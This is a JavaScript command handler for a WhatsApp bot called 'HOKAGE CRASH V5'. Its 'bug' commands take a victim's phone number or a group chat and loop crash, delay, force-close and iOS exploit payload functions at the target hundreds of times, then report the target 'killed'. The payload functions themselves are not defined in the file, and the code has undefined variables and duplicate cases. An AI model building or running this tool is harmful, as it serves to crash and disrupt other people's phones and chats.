// handler.js
import config from './config.js';

import { 
    getMessageInfo, 
    getGroupInfo, 
    checkIsOwner,
    getUserPermissions 
} from './Utils/messageUtils.js';


import {
  jidNormalizedUser,
  downloadMediaMessage,
  proto, 
  getContentType, 
  generateWAMessage, 
  generateWAMessageFromContent, 
  generateWAMessageContent,
  prepareWAMessageMedia, 
  downloadContentFromMessage   
} from 'baileys';

global.config = config;
global.autobio = true;


const runtime = (seconds) => {
    seconds = Number(seconds);
    const d = Math.floor(seconds / (3600 * 24));
    const h = Math.floor(seconds % (3600 * 24) / 3600);
    const m = Math.floor(seconds % 3600 / 60);
    const s = Math.floor(seconds % 60);
    
    const dDisplay = d > 0 ? d + 'd ' : '';
    const hDisplay = h > 0 ? h + 'h ' : '';
    const mDisplay = m > 0 ? m + 'm ' : '';
    const sDisplay = s > 0 ? s + 's' : '';
    
    return dDisplay + hDisplay + mDisplay + sDisplay;
};

const uptime = runtime(process.uptime());

export default async function handlerCommand(minato, msg,) {
    try {
const body = (
m.mtype === "conversation" ? m.message.conversation :
m.mtype === "imageMessage" ? m.message.imageMessage.caption :
m.mtype === "videoMessage" ? m.message.videoMessage.caption :
m.mtype === "extendedTextMessage" ? m.message.extendedTextMessage.text :
m.mtype === "buttonsResponseMessage" ? m.message.buttonsResponseMessage.selectedButtonId :
m.mtype === "listResponseMessage" ? m.message.listResponseMessage.singleSelectReply.selectedRowId :
m.mtype === "interactiveResponseMessage" ? JSON.parse(m.message.interactiveResponseMessage.nativeFlowResponseMessage.paramsJson).id :
m.mtype === "templateButtonReplyMessage" ? m.message.templateButtonReplyMessage.selectedId :
m.mtype === "messageContextInfo" ?
m.message.buttonsResponseMessage?.selectedButtonId ||
m.message.listResponseMessage?.singleSelectReply.selectedRowId ||
m.message.InteractiveResponseMessage.NativeFlowResponseMessage ||
m.text : "");
const prefix = (typeof body === "string" ? global.prefix.find(p => body.startsWith(p)) : null) || "";  
const isCmd = !!prefix;  
const args = isCmd ? body.slice(prefix.length).trim().split(/ +/).slice(1) : []; 
const command = isCmd ? body.slice(prefix.length).trim().split(/ +/)[0].toLowerCase() : "";
const text = args.join(" "); 
const fatkuns = m.quoted || m;
const quoted = ["buttonsMessage", "templateMessage", "product"].includes(fatkuns.mtype)
? fatkuns[Object.keys(fatkuns)[1] || Object.keys(fatkuns)[0]]
: fatkuns;
//======================
const botNumber = await minato.decodeJid(minato.user.id);
const premuser = JSON.parse(fs.readFileSync("./system/database/premium.json"));
const sender = m.sender;
const isCreator = [botNumber, ...global.owner].map(v => v.replace(/[^0-9]/g, "") + "@s.whatsapp.net").includes(m.sender);
const isPremium = [botNumber, ...global.owner, ...premuser.map(user => user.id.replace(/[^0-9]/g, "") + "@s.whatsapp.net")].includes(m.sender);
if (!minato.public && !isCreator) return;
//======================
const isGroup = m.chat.endsWith("@g.us");
const groupMetadata = isGroup ? await minato.groupMetadata(m.chat).catch(() => ({})) : {};
const participants = groupMetadata.participants || [];
const groupAdmins = participants.filter(v => v.admin).map(v => v.id);
const senderbot = m.key.fromMe ? minato.user.id.split(':')[0] + "@s.whatsapp.net" || minato.user.id : m.key.participant || m.key.remoteJid;
const senderId = senderbot.split('@')[0];
const isBotAdmins = groupAdmins.includes(botNumber);
const isAdmins = groupAdmins.includes(m.sender);
const groupName = groupMetadata.subject || "";
let example = (teks) => {
return `\n\`ᴡʀᴏɴɢ ᴄᴏᴍᴍᴀɴᴅ\` \n *ᴇxᴀᴍᴘʟᴇ ᴏғ ᴜsᴀɢᴇ* :*\nᴛʏᴘᴇ *cmd*${cmd}* ${teks}\n`
}

const jpegThumbnail = fs.existsSync('./image/hokage.jpg')
            ? fs.readFileSync('./image/hokage.jpg')
            : null;

        const HKQuoted = {
            key: {
                fromMe: false,
                participant: "0@s.whatsapp.net",
                remoteJid: "status@broadcast",
                id: "HKQuoted"
            },
            message: {
                extendedTextMessage: {
                    text: "𝙷𝙾𝙺𝙰𝙶𝙴 𝙲𝚁𝙰𝚂𝙷 𝚅𝟻",
                    title: "</> 𝙻𝙾𝚁𝙳 𝙼𝙸𝙽𝙰𝚃𝙾 𝙳𝙴𝚅",
                    contextInfo: {
                        forwardingScore: 999,
                        isForwarded: true,
                        externalAdReply: {
                            title: "</> 𝙻𝙾𝚁𝙳 𝙼𝙸𝙽𝙰𝚃𝙾 𝙳𝙴𝚅",
                            body: "telegram.com",
                            mediaType: 1,
                            sourceUrl: "https://telegram.com",
                            thumbnail: fs.existsSync('./media/thumb.jpg') ? fs.readFileSync('./media/thumb.jpg') : null,
                            renderLargerThumbnail: false,
                            showAdAttribution: false,
                        }
                    }
                }
            }
        };

        const from = m.key.remoteJid || "";

        const reply = (teks) => minato.sendMessage(m.chat, { text: teks }, { quoted: HKQuoted });

//=========== DONE RESPONSE FUNCTION =============
        async function doneress() {
            if (!text) throw "Done Response";
            let pepec = args[0]?.replace(/[^0-9]/g, "") || "";
            let ressdone = `
╭──────────────❍
│ ─( 𝑺𝒖𝒄𝒄𝒆𝒔𝒔𝒇𝒖𝒍𝒍𝒚 𝑲𝒊𝒍𝒍𝒆𝒅 𝑻𝒂𝒓𝒈𝒆𝒕 )─
│
│⪼ 𝑇𝑦𝑝𝑒 𝐵𝑢𝑔 : *${command}*
│⪼ 𝑇𝑎𝑟𝑔𝑒𝑡 : *${pepec}*
╰──────────────❍

 𝑷𝒍𝒆𝒂𝒔𝒆 𝑷𝒂𝒖𝒔𝒆 𝟏𝟎 𝑴𝒊𝒏𝒖𝒕𝒆𝒔
`;

            await minato.sendMessage(m.chat, {
                video: {
                    url: 'https://files.catbox.moe/k8cy1u.mp4'
                },
                caption: ressdone,
                gifPlayback: true,
                contextInfo: {
                    mentionedJid: [m.sender],
                    externalAdReply: {
                        showAdAttribution: false,
                        title: '𝙷𝙾𝙺𝙰𝙶𝙴 𝙲𝚁𝙰𝚂𝙷 𝚅𝟻',
                        body: '</> 𝙻𝙾𝚁𝙳 𝙼𝙸𝙽𝙰𝚃𝙾 𝙳𝙴𝚅',
                        thumbnailUrl: 'https://files.catbox.moe/s51p6p.jpg',
                        sourceUrl: 'https://whatsapp.com/channel/0029VbAj0uCLikg6Pfjs4i2u',
                        mediaType: 2,
                        renderLargerThumbnail: false
                    },
                    forwardedNewsletterMessageInfo: {
                        newsletterJid: '120363419855570475@newsletter',
                        newsletterName: '</> 𝙻𝙾𝚁𝙳 𝙼𝙸𝙽𝙰𝚃𝙾 𝙳𝙴𝚅',
                        serverMessageId: -1
                    }
                },
                headerType: 5,
                viewOnce: false
            }, { quoted: HKQuoted });
        }
    
console.log("┏━━━━━━━━━━━━━━━━━━━━━━━=");
console.log(`┃¤ ${chalk.hex("#FFD700").bold(" MASSAGE")} ${chalk.hex("#00FFFF").bold(`[${new Date().toLocaleTimeString()}]`)} `);
console.log(`┃¤ ${chalk.hex("#FF69B4")("💌 Sender:")} ${chalk.hex("#FFFFFF")(`${m.pushName} (${m.sender})`)} `);
console.log(`┃¤ ${chalk.hex("#FFA500")("📍 In:")} ${chalk.hex("#FFFFFF")(`${groupName || "Private Chat"}`)} `);
console.log(`┃¤ ${chalk.hex("#00FF00")("📝 message :")} ${chalk.hex("#FFFFFF")(`${body || m?.mtype || "Unknown"}`)} `);
console.log("┗━━━━━━━━━━━━━━━━━━━━━━━=")}
//======================
switch (command) {
// ================= ( Case Public )=====================
case "menu":
            case "minato": {
                await minato.sendMessage(m.chat, { react: { text: '⌛', key: m.key } });
                await minato.sendMessage(m.chat, { react: { text: '⏳', key: m.key } });
                await minato.sendMessage(m.chat, { react: { text: '✅', key: m.key } });

                let Menu = `
━━━━━━━━━━━━━━━━━━━━
    ʙᴏᴛ ɪɴғᴏ
━━━━━━━━━━━━━━━━━━━━
𐓷  _ᴄʀᴇᴀᴛᴏʀ: </> 𝙻𝙾𝚁𝙳 𝙼𝙸𝙽𝙰𝚃𝙾 𝙳𝙴𝚅_
𐓷  _ʙᴏᴛ ɴᴀᴍᴇ: 𝙷𝙾𝙺𝙰𝙶𝙴 𝙲𝚁𝙰𝚂𝙷 𝚅𝟻_
𐓷  _ᴠᴇʀ𝚜ɪᴏɴ: v5.0.0_
𐓷  _𝚜ᴛᴀᴛᴜᴛ:  ᴀᴄᴛɪғ_
𐓷  _ʀᴜɴᴛɪᴍᴇ: ${runtime(process.uptime())}_
𐓷  _ᴘʀᴇғɪ𝚡ᴇ: мᴜʟᴛɪ ᴘʀᴇғɪx_

━━━━━━━━━━━━━━━━━━━━
    𝙱𝚄𝙶 𝙼𝙴𝙽𝚄
━━━━━━━━━━━━━━━━━━━━

𐓷 _ᴄʀᴀsʜ-ᴀɴᴅʀᴏ_
𐓷 _ᴅᴇʟᴀʏ-ᴀɴᴅʀᴏ_
𐓷 _ғᴄ-ᴀɴᴅʀᴏ_
𐓷 _ᴇxᴘʟᴏɪᴛ-ɪᴏs_
𐓷 _ᴄʀᴀsʜ-ɢᴄ_

━━━━━━━━━━━━━━━━━━━━
    𝙾𝚆𝙽𝙴𝚁 𝙼𝙴𝙽𝚄
━━━━━━━━━━━━━━━━━━━━

𐓷 _ᴀᴅᴅᴘʀᴇᴍ_ 
𐓷 _ᴅᴇʟᴘʀᴇᴍ_ 
𐓷 _sᴇʟғ_ 
𐓷 _ᴘᴜʙʟɪᴄ_ 
𐓷 _sᴘᴇᴇᴅ_ 
𐓷 _ᴘɪɴɢ_ 
𐓷 _ʀᴇsᴛᴀʀᴛ_ 
𐓷 _ʀᴇǫᴜᴇsᴛ_ 

━━━━━━━━━━━━━━━━━━━━
    𝙾𝚃𝙷𝙴𝚁 𝙼𝙴𝙽𝚄
━━━━━━━━━━━━━━━━━━━━

𐓷 _sᴜᴘᴘᴏʀᴛ_
𐓷 _ᴏᴡɴᴇʀ_
𐓷 _ᴄʟᴇᴀʀʙᴜɢs_ 

> 𝙿𝙾𝚆𝙴𝚁𝙴𝙳 𝙱𝚈 </> 𝙻𝙾𝚁𝙳 𝙼𝙸𝙽𝙰𝚃𝙾 𝙳𝙴𝚅`;

                await minato.sendMessage(m.chat, {
                    image: { url: "https://files.catbox.moe/s51p6p.jpg" },
                    caption: Menu
                }, { quoted: HKQuoted });
            }
            break;
 // ================ PUBLIC MODE ====================
            case "public": {
                if (!isCreator) return reply("*⛔ Access denied: this command is restricted to the bot owner.*");
                minato.public = true;
                reply("*successfully changed to Public Mode*");
            }
            break;

// ==================== SELF MODE ====================
            case "self": {
                if (!isCreator) return reply("*⛔ Access denied: this command is restricted to the bot owner.*");
                minato.public = false;
                reply("*successfully changed to Self Mode*");
            }
            break;

 // ============= OWNER COMMAND ====================
            case 'owner': {
                const owners = [
                    { name: "ʟᴏʀᴅ ᴍɪɴᴀᴛᴏ ᴅᴇᴠ", number: "242068906671" },
                ];

                const vcards = owners.map(owner =>
                    `BEGIN:VCARD\nVERSION:3.0\nFN:</> ${owner.name}\nTEL;type=CELL;type=VOICE;waid=${owner.number}:+${owner.number}\nEND:VCARD`
                );

                await minato.sendMessage(m.chat, {
                    contacts: {
                        contacts: vcards.map(vcard => ({ vcard }))
                    }
                }, { quoted: HKQuoted });
            }
            break;

 // ============= ADD PREMIUM ====================
            case "addprem": {
                if (!isCreator) return reply("*⛔ Access denied: this command is restricted to the bot owner.*");
                if (!text) return reply("❌ Example: /addprem (number)");
                let user = text.replace(/[^\d]/g, "");
                addPremiumUser(user, 30);
                reply(`✅ 𝖲𝗎𝖼𝖼𝖾𝗌𝖥𝗎𝗅𝗅𝗒 𝖠𝖽𝖽 𝖯𝗋𝖾𝗆𝗂𝗎𝗆 :\n• ${user} ( 30 days )`);
            }
            break;

 // ============ DELETE PREMIUM ====================
            case "delprem": {
                if (!isCreator) return reply("*⛔ Access denied: this command is restricted to the bot owner.*");
                if (!text) return reply("❌ Example: /delprem (number)");
                let user = text.replace(/[^\d]/g, "");
                let removed = delPremiumUser(user);
                reply(removed ? `✅ 𝖲𝗎𝖼𝖼𝖾𝗌𝖥𝗎𝗅𝗅𝗒 𝖱𝖾𝗆𝗈𝗏𝖾𝖽 𝖯𝗋𝖾𝗆𝗂𝗎𝗆 𝖴𝗌𝖾𝗋\n• ${user}` : "❌ User is not in premium list");
            }
            break;

 // ============= BUG COMMANDS ====================
            case "delay-andro": {
                if (!isCreator) return reply("*⛔ Access denied: this command is restricted to the bot owner.*");
                if (!text) return reply(`*Format ❌*\nExample : ${command} 242xxx`);

                const PROTECTED_NUMBER = ["242040158758", "242068906671", "24177474264"];
                let victim = args[0]?.replace(/[^0-9]/g, "") || "";

                if (victim === PROTECTED_NUMBER[0] || victim === PROTECTED_NUMBER[1] || victim === PROTECTED_NUMBER[2]) {
                    return reply("❌ ɪᴍᴘᴏssɪʙʟᴇ ᴛᴏ ʙᴜɢ ᴛʜɪs ɴᴜᴍʙᴇʀ");
                }

                let target = victim + '@s.whatsapp.net';

                await reply(`
 『 *PROCESS KILL TARGET* 』

𝑇𝑎𝑟𝑔𝑒𝑡 : ${victim}
𝐶𝑜𝑚𝑚𝑎𝑛𝑑 : ${command}

© 𝙷𝙾𝙺𝙰𝙶𝙴 𝙲𝚁𝙰𝚂𝙷 𝚅𝟻`);

                await minato.sendMessage(from, { react: { text: "⌛", key: m.key } });
                await minato.sendMessage(from, { react: { text: "⏳", key: m.key } });

                await doneress();

                for (let i = 0; i < 350; i++) {
                    await xxx(minato, target);
                    await sleep(2000);
                    await MarkDelayHardInvis(minato, target);
                    await sleep(2000);
                    await ghj(minato, target);
                    await sleep(2000);
                    await SuperBugs(minato, target);
                    await sleep(2000);
                    await MarkDelayHardInvis(minato, target);
                    await sleep(2000);
                    await CV14(minato, target);
                    await sleep(2000);
                    await MakluGwEvve(target);
                }
                await minato.sendMessage(from, { react: { text: "✅", key: m.key } });
            }
            break;

            case "crash-andro": {
                if (!isCreator) return reply("*⛔ Access denied: this command is restricted to the bot owner.*");
                if (!text) return reply(`*Format ❌*\nExample : ${command} 242xxx`);

                const PROTECTED_NUMBER = ["242040158758", "242068906671", "24177474264"];
                let victim = args[0]?.replace(/[^0-9]/g, "") || "";

                if (victim === PROTECTED_NUMBER[0] || victim === PROTECTED_NUMBER[1] || victim === PROTECTED_NUMBER[2]) {
                    return reply("❌ ɪᴍᴘᴏssɪʙʟᴇ ᴛᴏ ʙᴜɢ ᴛʜɪs ɴᴜᴍʙᴇʀ");
                }

                let target = victim + '@s.whatsapp.net';

                await reply(`
 『 *PROCESS KILL TARGET* 』

𝑇𝑎𝑟𝑔𝑒𝑡 : ${victim}
𝐶𝑜𝑚𝑚𝑎𝑛𝑑 : ${command}

© 𝙷𝙾𝙺𝙰𝙶𝙴 𝙲𝚁𝙰𝚂𝙷 𝚅𝟻`);

                await minato.sendMessage(from, { react: { text: "⌛", key: m.key } });
                await minato.sendMessage(from, { react: { text: "⏳", key: m.key } });

                await doneress();

                for (let i = 0; i < 305; i++) {
                    await ClickButton(target);
                    await sleep(2000);
                    await ClickButton(target);
                    await sleep(2000);
                    await LoseBuldo(target);
                    await sleep(2000);
                    await bulldozer(minato, target);
                    await sleep(2000);
                    await bulldozer(minato, target);
                    await sleep(2000);
                    await ziperrsedot(target, true);
                }
                await minato.sendMessage(from, { react: { text: "✅", key: m.key } });
            }
            break;

            case "fc-andro": {
                if (!isCreator) return reply("*⛔ Access denied: this command is restricted to the bot owner.*");
                if (!text) return reply(`*Format ❌*\nExample : ${command} 242xxx`);

                const PROTECTED_NUMBER = ["242040158758", "242068906671", "24177474264"];
                let victim = args[0]?.replace(/[^0-9]/g, "") || "";

                if (victim === PROTECTED_NUMBER[0] || victim === PROTECTED_NUMBER[1] || victim === PROTECTED_NUMBER[2]) {
                    return reply("❌ ɪᴍᴘᴏssɪʙʟᴇ ᴛᴏ ʙᴜɢ ᴛʜɪs ɴᴜᴍʙᴇʀ");
                }

                let target = victim + '@s.whatsapp.net';

                await reply(`
 『 *PROCESS KILL TARGET* 』

𝑇𝑎𝑟𝑔𝑒𝑡 : ${victim}
𝐶𝑜𝑚𝑚𝑎𝑛𝑑 : ${command}

© 𝙷𝙾𝙺𝙰𝙶𝙴 𝙲𝚁𝙰𝚂𝙷 𝚅𝟻`);

                await minato.sendMessage(from, { react: { text: "⌛", key: m.key } });
                await minato.sendMessage(from, { react: { text: "⏳", key: m.key } });

                await doneress();

                for (let i = 0; i < 350; i++) {
                    await Whatsapps(minato, target);
                    await sleep(2000);
                    await ForcloseClick(minato, target);
                    await sleep(2000);
                    await Whatsapps(minato, target);
                    await sleep(2000);
                    await ForcloseClick(minato, target);
                }
                await minato.sendMessage(from, { react: { text: "✅", key: m.key } });
            }
            break;

            case "exploit-ios": {
                if (!isCreator) return reply("*⛔ Access denied: this command is restricted to the bot owner.*");
                if (!text) return reply(`*Format ❌*\nExample : ${command} 242xxx`);

                const PROTECTED_NUMBER = ["242040158758", "242068906671", "24177474264"];
                let victim = args[0]?.replace(/[^0-9]/g, "") || "";

                if (victim === PROTECTED_NUMBER[0] || victim === PROTECTED_NUMBER[1] || victim === PROTECTED_NUMBER[2]) {
                    return reply("❌ ɪᴍᴘᴏssɪʙʟᴇ ᴛᴏ ʙᴜɢ ᴛʜɪs ɴᴜᴍʙᴇʀ");
                }

                let target = victim + '@s.whatsapp.net';

                await reply(`
 『 *PROCESS KILL TARGET* 』

𝑇𝑎𝑟𝑔𝑒𝑡 : ${victim}
𝐶𝑜𝑚𝑚𝑎𝑛𝑑 : ${command}

© 𝙷𝙾𝙺𝙰𝙶𝙴 𝙲𝚁𝙰𝚂𝙷 𝚅𝟻`);

                await minato.sendMessage(from, { react: { text: "⌛", key: m.key } });
                await minato.sendMessage(from, { react: { text: "⏳", key: m.key } });

                await doneress();

                for (let i = 0; i < 350; i++) {
                    await IosInvisible(minato, target);
                    await sleep(2000);
                    await StickerCrash(minato, target);
                    await sleep(2000);
                    await IosInvis(target);
                    await sleep(2000);
                    await StickerCrash(minato, target);
                }
                await minato.sendMessage(from, { react: { text: "✅", key: m.key } });
            }
            break;

            case 'crash-gc': {
                if (!isCreator) return reply("*⛔ Access denied: this command is restricted to the bot owner.*");

                await minato.sendMessage(from, { react: { text: "⌛", key: m.key } });
                await minato.sendMessage(from, { react: { text: "⏳", key: m.key } });

                for (let i = 0; i < 350; i++) {
                    await KJH(m.chat);
                    await sleep(2000);
                    await BnAM(m.chat);
                    await sleep(2000);
                    await KJH(m.chat);
                    await sleep(2000);
                    await BnAM(m.chat);
                }
                await minato.sendMessage(from, { react: { text: "✅", key: m.key } });
            }
            break;

  // ============= PING COMMAND ====================
            case 'ping':
            case 'p': {
                let start = new Date();
                let { key } = await minato.sendMessage(from, { text: "*Checking latency.....*" }, { quoted: HKQuoted });
                let done = new Date() - start;
                let lod = `*Pong*:\n> ⏱️ ${done}ms (${Math.round(done / 100) / 10}s)`;

                await sleep(1000);
                await minato.sendMessage(from, { text: lod, edit: key });
            }
            break;

 // ========= RESTART COMMAND ====================
            case "restart":
            case "rst":
            case "restartbot": {
                await reply("_restart server_ . . .");
                var file = await fs.readdirSync("./session");
                var anu = await file.filter(i => i !== "creds.json");
                for (let t of anu) {
                    await fs.unlinkSync(`./session/${t}`);
                }
                await reply("Restarting bot...");
                process.exit(0);
            }
            break;

 // ============= REQUEST/REPORT BUG ===============
            case 'request':
            case 'reportbug': {
                if (!isCreator) return reply("*⛔ Access denied: this command is restricted to the bot owner.*");
                if (!text) return reply(`Example : ${command} Hi developer one command not working`);

                let textt = `*| REQUEST/BUG |*`;
                let teks1 = `\n\n*User* : @${senderJid.split("@")[0]}\n*Request/Bug* : ${text}`;
                let teks2 = `\n\nHi ${senderJid.split("@")[0]}, Your request has been forwarded to my Owner*.\n*Please wait...*`;

                for (let i of global.owner) {
                    await minato.sendMessage(i + "@s.whatsapp.net", {
                        text: textt + teks1,
                        mentions: [senderJid],
                    }, { quoted: HKQuoted });
                }

                await minato.sendMessage(m.chat, {
                    text: textt + teks2 + teks1,
                    mentions: [senderJid],
                }, { quoted: HKQuoted });
            }
            break;

// ========= CLEAR BUGS ====================
            case 'clearbugs': {
                if (!isCreator) return reply("*⛔ Access denied: this command is restricted to the bot owner.*");
                if (!text) return reply(`*Invalid format ❌*\nExample: ${command} 242xxx`);

                let target = m.mentionedJid[0]
                    ? m.mentionedJid[0]
                    : m.quoted
                        ? m.quoted.sender
                        : text.replace(/[^0-9]/g, '') + "@s.whatsapp.net";

                await minato.sendMessage(target, { text: '\n'.repeat(500) }, { quoted: HKQuoted });
            }
            break;
 // =========== SUPPORT COMMAND =========
            case 'support': {
                if (!isCreator) return reply("*⛔ Access denied: this command is restricted to the bot owner.*");

                let support = `
*</> 𝙻𝙾𝚁𝙳 𝙼𝙸𝙽𝙰𝚃𝙾 𝙳𝙴𝚅 𝚂𝚄𝙿𝙿𝙾𝚁𝚃*

*𝙱𝙾𝚃 𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙴𝚁 :* </> 𝙻𝙾𝚁𝙳 𝙼𝙸𝙽𝙰𝚃𝙾 𝙳𝙴𝚅
*𝚃𝙴𝙻𝙴𝙶𝚁𝙰𝙼 :* https://t.me/MinatoDevNinja

*𝚆𝙷𝙰𝚃𝚂𝙰𝙿𝙿 𝙲𝙷𝙰𝙽𝙽𝙴𝙻*
https://whatsapp.com/channel/0029VbAj0uCLikg6Pfjs4i2u

> 𝙿𝙾𝚆𝙴𝚁𝙴𝙳 𝙱𝚈 </> 𝙻𝙾𝚁𝙳 𝙼𝙸𝙽𝙰𝚃𝙾 𝙳𝙴𝚅`;

                await minato.sendMessage(m.chat, {
                    text: support,
                    contextInfo: {
                        mentionedJid: [senderJid],
                        isForwarded: true,
                        externalAdReply: {
                            showAdAttribution: false,
                            renderLargerThumbnail: true,
                            title: `𝙷𝙾𝙺𝙰𝙶𝙴 𝙲𝚁𝙰𝚂𝙷 𝚅𝟻`,
                            body: `</> 𝙻𝙾𝚁𝙳 𝙼𝙸𝙽𝙰𝚃𝙾 𝙳𝙴𝚅`,
                            mediaType: 1,
                            thumbnailUrl: 'https://files.catbox.moe/s51p6p.jpg',
                            thumbnail: ``,
                            sourceUrl: `https://whatsapp.com/channel/0029VbAj0uCLikg6Pfjs4i2u`
                        }
                    }
                }, { quoted: HKQuoted });
            }
            break;
//============================
// 𝗖𝗔𝗦𝗘 𝗔𝗗𝗗 𝗣𝗥𝗘𝗠 | 𝗗𝗘𝗟 𝗣𝗥𝗘𝗠
//============================
case "addprem": {
if (!isCreator) return m.reply(mess.owner);
if (!text) return m.reply("❌ Example: /addprem (number)");
let user = text.replace(/[^\d]/g, "");
addPremiumUser(user, 30);
m.reply(`✅ 𝖲𝗎𝖼𝖼𝖾𝗌𝖥𝗎𝗅𝗅𝗒 𝖠𝖽𝖽 𝖯𝗋𝖾𝗆𝗂𝗎𝗆 :\n• ${user} ( 30 days )`)}
break;
//======================
case "delprem": {
if (!isCreator) return m.reply(mess.owner);
if (!text) return m.reply("❌ Example: /delprem (number)");
let user = text.replace(/[^\d]/g, ""); 
let removed = delPremiumUser(user);
m.reply(removed ? `✅ 𝖲𝗎𝖼𝖼𝖾𝗌𝖥𝗎𝗅𝗅𝗒 𝖱𝖾𝗆𝗈𝗏𝖾𝖽 𝖯𝗋𝖾𝗆𝗂𝗎𝗆 𝖴𝗌𝖾𝗋\n• ${user}` : "❌ User is not in premium list")}
break;

//=============≠≠==========
default:
}} catch (err) {
console.log('\x1b[1;31m'+err+'\x1b[0m')}}

    